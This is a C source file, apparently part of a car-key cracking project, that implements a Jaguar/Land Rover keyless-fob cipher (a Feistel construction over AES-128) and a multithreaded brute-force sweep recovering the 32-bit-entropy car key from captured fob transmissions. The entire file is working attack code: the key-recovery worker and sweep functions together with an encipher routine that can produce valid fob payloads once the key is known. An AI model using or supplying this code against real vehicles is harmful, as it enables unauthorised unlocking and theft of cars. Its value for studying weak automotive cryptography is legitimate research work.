#include "jlr.h"
#include <string.h>
#include <pthread.h>

// Jaguar/Land Rover "Ford V1 (JLR)" keyless fob cipher + 2^32 key-recovery sweep. Faithful port of
// keeloq-crack/arke_jaguar_jlr.py. The 8 rolling bytes are enciphered under a 16-byte car key with a
// 3-round Feistel whose round function is AES-128: F_i(x)=AES128(K, 0x00*12||x)[4i:4i+4], i=1,2,3.
// plaintext = button(1)||counter(3 BE)||fob_id(4 BE). The key has the reduced form K = X||~X||~X||X
// (32 bits of real entropy), so it is recoverable by a 2^32 sweep (hardware AES on the 808).

static const uint8_t SBOX[256] = {
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16};
static const uint8_t RCON[10] = {0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};

void jlr_aes128_expand(const uint8_t key[16], uint8_t rk[176]) {
    memcpy(rk, key, 16);
    for (int i = 4; i < 44; i++) {
        uint8_t t[4];
        memcpy(t, rk + (i - 1) * 4, 4);
        if (i % 4 == 0) {
            uint8_t a = t[0];
            t[0] = SBOX[t[1]] ^ RCON[i / 4 - 1];
            t[1] = SBOX[t[2]];
            t[2] = SBOX[t[3]];
            t[3] = SBOX[a];
        }
        for (int j = 0; j < 4; j++) rk[i * 4 + j] = rk[(i - 4) * 4 + j] ^ t[j];
    }
}

static inline uint8_t xtime(uint8_t x) { return (uint8_t)((x & 0x80) ? ((x << 1) ^ 0x1b) : (x << 1)); }

// Scalar AES-128 encrypt one block (column-major state, matching the Python port exactly).
static void aes128_encrypt_scalar(const uint8_t rk[176], const uint8_t in[16], uint8_t out[16]) {
    uint8_t s[16];
    for (int i = 0; i < 16; i++) s[i] = in[i] ^ rk[i];
    for (int rnd = 1; rnd <= 10; rnd++) {
        for (int i = 0; i < 16; i++) s[i] = SBOX[s[i]];
        uint8_t t[16]; memcpy(t, s, 16);
        for (int r = 1; r < 4; r++) for (int c = 0; c < 4; c++) s[r + 4 * c] = t[r + 4 * ((c + r) % 4)];
        if (rnd != 10) {
            for (int c = 0; c < 4; c++) {
                uint8_t col[4]; memcpy(col, s + 4 * c, 4);
                for (int r = 0; r < 4; r++)
                    s[4*c+r] = (uint8_t)(xtime(col[r]) ^ (xtime(col[(r+1)%4]) ^ col[(r+1)%4])
                                         ^ col[(r+2)%4] ^ col[(r+3)%4]);
            }
        }
        for (int i = 0; i < 16; i++) s[i] ^= rk[rnd * 16 + i];
    }
    memcpy(out, s, 16);
}

// Pluggable AES block fn (scalar default; hardware installed by jlr_aes_armv8.c after a self-test).
jlr_aes_block_fn jlr_aes_block = aes128_encrypt_scalar;

static void round_f(const uint8_t rk[176], const uint8_t half[4], int i, uint8_t out4[4]) {
    uint8_t block[16]; memset(block, 0, 12); memcpy(block + 12, half, 4);
    uint8_t enc[16];
    jlr_aes_block(rk, block, enc);
    memcpy(out4, enc + 4 * i, 4);
}
static inline void xor4(const uint8_t a[4], const uint8_t b[4], uint8_t o[4]) {
    for (int i = 0; i < 4; i++) o[i] = a[i] ^ b[i];
}

void jlr_decipher_rk(const uint8_t rk[176], const uint8_t payload[8], uint8_t plain[8]) {
    uint8_t l[4], r[4], f[4], m1[4], m2[4], m3[4];
    memcpy(l, payload, 4); memcpy(r, payload + 4, 4);
    round_f(rk, r, 1, f);  xor4(l, f, m1);
    round_f(rk, m1, 2, f); xor4(r, f, m2);
    round_f(rk, m2, 3, f); xor4(m1, f, m3);
    memcpy(plain, m3, 4); memcpy(plain + 4, m2, 4);
}
void jlr_decipher(const uint8_t key[16], const uint8_t payload[8], uint8_t plain[8]) {
    uint8_t rk[176]; jlr_aes128_expand(key, rk); jlr_decipher_rk(rk, payload, plain);
}
void jlr_encipher(const uint8_t key[16], const uint8_t plain[8], uint8_t payload[8]) {
    uint8_t rk[176]; jlr_aes128_expand(key, rk);
    uint8_t m3[4], m2[4], f[4], m1[4], r[4], l[4];
    memcpy(m3, plain, 4); memcpy(m2, plain + 4, 4);
    round_f(rk, m2, 3, f); xor4(m3, f, m1);
    round_f(rk, m1, 2, f); xor4(m2, f, r);
    round_f(rk, r, 1, f);  xor4(m1, f, l);
    memcpy(payload, l, 4); memcpy(payload + 4, r, 4);
}

static inline void key_from_x(uint32_t x, uint8_t key[16]) {
    uint8_t xb[4] = {(uint8_t)(x>>24),(uint8_t)(x>>16),(uint8_t)(x>>8),(uint8_t)x};
    uint8_t nb[4] = {(uint8_t)~xb[0],(uint8_t)~xb[1],(uint8_t)~xb[2],(uint8_t)~xb[3]};
    memcpy(key+0, xb, 4); memcpy(key+4, nb, 4); memcpy(key+8, nb, 4); memcpy(key+12, xb, 4);
}
static inline int fold_ok(const uint8_t plain[8], uint16_t folded) {
    uint32_t serial = ((uint32_t)plain[4]<<24)|((uint32_t)plain[5]<<16)|((uint32_t)plain[6]<<8)|plain[7];
    uint16_t f = (uint16_t)(((serial >> 16) & 0xFFFF) ^ (serial & 0xFFFF));
    return f == folded;
}
static inline int btn_ok(uint8_t b) { return b == 0x01 || b == 0x02 || b == 0x04; }

// ---- 2^32 key-recovery sweep ----
#define JLR_CHUNK (1u << 20)
typedef struct {
    uint8_t p1[8], p2[8]; uint16_t folded; int has2;
    uint64_t end;
    volatile int* cancel; volatile uint64_t* scanned;
    uint64_t* next; int64_t* found;
} jlr_ctx;

static void* jlr_worker(void* arg) {
    jlr_ctx* c = (jlr_ctx*)arg;
    uint8_t key[16], rk[176], plain[8];
    for (;;) {
        if (*c->cancel || __atomic_load_n(c->found, __ATOMIC_RELAXED) >= 0) return NULL;
        uint64_t base = __atomic_fetch_add(c->next, JLR_CHUNK, __ATOMIC_RELAXED);
        if (base >= c->end) return NULL;
        uint64_t lim = base + JLR_CHUNK; if (lim > c->end) lim = c->end;
        for (uint64_t xv = base; xv < lim; xv++) {
            uint32_t x = (uint32_t)xv;
            key_from_x(x, key);
            jlr_aes128_expand(key, rk);
            jlr_decipher_rk(rk, c->p1, plain);
            if (btn_ok(plain[0]) && fold_ok(plain, c->folded)) {
                if (!c->has2) { int64_t e=-1; __atomic_compare_exchange_n(c->found,&e,(int64_t)x,0,__ATOMIC_RELAXED,__ATOMIC_RELAXED); return NULL; }
                uint8_t plain2[8];
                jlr_decipher_rk(rk, c->p2, plain2);
                if (btn_ok(plain2[0]) && fold_ok(plain2, c->folded)) {
                    int64_t e=-1; __atomic_compare_exchange_n(c->found,&e,(int64_t)x,0,__ATOMIC_RELAXED,__ATOMIC_RELAXED); return NULL;
                }
            }
        }
        __atomic_fetch_add(c->scanned, lim - base, __ATOMIC_RELAXED);
    }
}

int64_t jlr_sweep(const uint8_t payload1[8], uint16_t folded,
                  const uint8_t payload2[8], int has2,
                  uint64_t x_start, uint64_t x_count, int threads,
                  volatile int* cancel, volatile uint64_t* scanned) {
    if (threads < 1) threads = 1; if (threads > 64) threads = 64;
    uint64_t end = x_start + x_count; if (end > (1ULL << 32)) end = 1ULL << 32;
    uint64_t next = x_start; int64_t found = -1; *scanned = 0;
    jlr_ctx ctx; memset(&ctx, 0, sizeof ctx);
    memcpy(ctx.p1, payload1, 8); if (payload2) memcpy(ctx.p2, payload2, 8);
    ctx.folded = folded; ctx.has2 = has2; ctx.end = end;
    ctx.cancel = cancel; ctx.scanned = scanned; ctx.next = &next; ctx.found = &found;
    pthread_t th[64]; int n = 0;
    for (int t = 0; t < threads; t++) if (pthread_create(&th[t], NULL, jlr_worker, &ctx) == 0) n++;
    for (int t = 0; t < n; t++) pthread_join(th[t], NULL);
    return __atomic_load_n(&found, __ATOMIC_RELAXED);
}

#if defined(__aarch64__)
extern int jlr_aes_armv8_install(void);
#endif
int jlr_init(void) {
#if defined(__aarch64__)
    return jlr_aes_armv8_install();
#else
    return 0;
#endif
}
